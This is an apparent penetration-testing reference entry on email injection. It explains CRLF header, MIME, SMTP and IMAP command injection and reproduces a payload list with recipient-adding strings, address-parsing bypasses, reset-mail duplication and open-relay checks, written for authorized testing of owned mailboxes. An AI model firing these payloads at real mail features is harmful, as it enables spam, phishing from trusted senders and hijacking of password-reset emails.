<!-- status: done -->
## WEB-HUNT-19 · Email (SMTP, IMAP and MIME) Injection {#web-hunt-19}

> **Source — OWASP-Hunting v1.0.2** · repo category `Email-Injection` · group *Injection*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]

### In plain English [SRB]
Header/body injection into mail-sending features lets you add recipients, spoof headers, or inject SMTP commands.

### Description
Email injection occurs when user input is placed into a mail message or protocol command without stripping CR/LF or MIME structure. Typical sinks are contact and invite forms, password-reset mailers, "send to a friend" features and webmail clients (IMAP/SMTP command injection). Impact includes spamming, phishing from a trusted sender, reset-link redirection, header spoofing and data exfiltration via added recipients.

### Common Attack Vectors
- To, From, Subject, Reply-To and custom headers built from form input
- Additional `Cc:` and `Bcc:` recipients added with CR/LF
- Body injection through a header that ends the header block early
- MIME boundary and content-type manipulation, HTML injection in HTML email
- IMAP/SMTP command injection in webmail and mail-proxy features
- Email-address parsing differences (quoted local parts, comments, encoded words) that bypass validation or domain allow-lists
- Password-reset and invitation mailers where the recipient can be duplicated

### Testing Approach
Use mailboxes you own. Add a second recipient you control through a CRLF in the field and check which mailbox receives the message and with what headers. Compare how the validator and the mail library parse the same address; mismatches create allow-list bypasses. For webmail and mail proxies, inject protocol commands such as `NOOP` and observe protocol-level errors. Do not email third parties or send bulk messages.

### References
- [OWASP WSTG: Testing for IMAP/SMTP Injection](https://owasp.org/www-project-web-security-testing-guide/)
- [RFC 5322: Internet Message Format](https://www.rfc-editor.org/rfc/rfc5322.html)
- [RFC 3501: IMAP4rev1](https://www.rfc-editor.org/rfc/rfc3501.html)

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>email-injection-payloads.txt</code> — 102 lines [OWASP-Hunting]</summary>

~~~~text
# Email Injection Payloads
# Use addresses and mailboxes you control: tester@oast.example.test is the controlled recipient.

# CRLF header injection in an email field (add recipients)
victim@example.test%0d%0aCc:tester@oast.example.test
victim@example.test%0d%0aBcc:tester@oast.example.test
victim@example.test%0aBcc:tester@oast.example.test
victim@example.test\r\nBcc:tester@oast.example.test
victim@example.test\nBcc:tester@oast.example.test
victim@example.test%0d%0aTo:tester@oast.example.test
victim@example.test,tester@oast.example.test
victim@example.test;tester@oast.example.test
victim@example.test tester@oast.example.test
victim@example.test%0d%0aReply-To:tester@oast.example.test
victim@example.test%0d%0aFrom:tester@oast.example.test

# Subject and name field injection
Hello%0d%0aBcc:tester@oast.example.test
Hello\r\nBcc:tester@oast.example.test
Hello%0aCc:tester@oast.example.test
Hello%0d%0aX-Injected:%20email-marker
Hello%0d%0aContent-Type:%20text/html

# Body injection (end header block, start body)
Hello%0d%0a%0d%0aemail-body-marker
Hello%0d%0a%0d%0a<h1>email-html-marker</h1>
Hello\r\n\r\nemail-body-marker

# MIME structure injection
Hello%0d%0aContent-Type:%20multipart/mixed;%20boundary=email-boundary%0d%0a%0d%0a--email-boundary%0d%0aContent-Type:%20text/plain%0d%0a%0d%0aemail-mime-marker%0d%0a--email-boundary--
Hello%0d%0aMIME-Version:%201.0%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<b>email-mime-marker</b>

# Encoded-word and unicode variants
=?UTF-8?B?dmljdGltQGV4YW1wbGUudGVzdA==?=
=?UTF-8?Q?victim=40example.test?=
victim@example.test%E5%98%8A%E5%98%8DBcc:tester@oast.example.test
victim@example.test%c4%8d%c4%8aBcc:tester@oast.example.test
%00victim@example.test

# Address-parsing confusion (validator vs mail library disagree on the domain)
"victim@example.test"@oast.example.test
victim@example.test@oast.example.test
victim%40example.test@oast.example.test
victim@example.test(comment)@oast.example.test
victim(comment)@example.test
"victim@example.test x"@oast.example.test
victim@example.test%0d@oast.example.test
victim@[203.0.113.10]
victim@example.test.
victim@oast.example.test\.example.test
tester@oast.example.test!example.test@example.test
"<script>"@example.test
<tester@oast.example.test>@example.test
victim@oast.example.test,victim@example.test
victim+tag@example.test
VICTIM@EXAMPLE.TEST
vict\ im@example.test
a@b@c@example.test

# Local-part trick with the target domain as a sub-label of a controlled domain
victim@example.test.oast.example.test
victim@oast.example.test#@example.test
victim@oast.example.test?@example.test

# Reset / invitation duplication (array or duplicated parameter: see HTTP-Parameter-Pollution)
email=victim@example.test&email=tester@oast.example.test
email[]=victim@example.test&email[]=tester@oast.example.test
{"email":["victim@example.test","tester@oast.example.test"]}
{"email":"victim@example.test","email":"tester@oast.example.test"}
email=victim@example.test%0d%0acc:tester@oast.example.test

# HTML injection in HTML email (link or image to a controlled host)
<a href="https://oast.example.test/email-link">email-link-marker</a>
<img src="https://oast.example.test/email-pixel.png">
<form action="https://oast.example.test/email-form"><button>email-form-marker</button></form>

# SMTP command injection (webmail or mail proxy sending to a back end; in a field that becomes an SMTP command argument)
tester@oast.example.test>%0d%0aRCPT TO:<tester@oast.example.test
tester@oast.example.test>%0d%0aDATA%0d%0aSubject: smtp-marker%0d%0a%0d%0aSMTP-body-marker%0d%0a.%0d%0a
MAIL FROM:<tester@oast.example.test>%0d%0aRCPT TO:<tester@oast.example.test>
%0d%0aNOOP%0d%0a
%0d%0aRSET%0d%0a
%0d%0aVRFY tester%0d%0a
%0d%0aEXPN tester%0d%0a

# IMAP command injection (a mailbox name or message number placed into a command; marker commands only)
INBOX%0d%0aA001 NOOP
INBOX" %0d%0aA002 CAPABILITY %0d%0a"
1%0d%0aA003 NOOP
INBOX%0d%0aA004 LIST "" "*"
INBOX%0d%0aA005 LOGOUT
1:* FLAGS)%0d%0aA006 NOOP%0d%0a(
INBOX" (RFC822.SIZE) %0d%0aA007 NOOP %0d%0a"

# Mail header spoofing checks (SPF/DKIM/DMARC alignment; send only to your own mailbox)
# dig +short TXT example.test
# dig +short TXT _dmarc.example.test
# dig +short TXT default._domainkey.example.test

# Open mail relay checks (run only against hosts you own)
# swaks --to tester@oast.example.test --from external@oast.example.test --server mail.example.test
# nmap --script smtp-open-relay -p 25 mail.example.test
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `Email-Injection` (README + email-injection-payloads.txt), MIT-licensed.
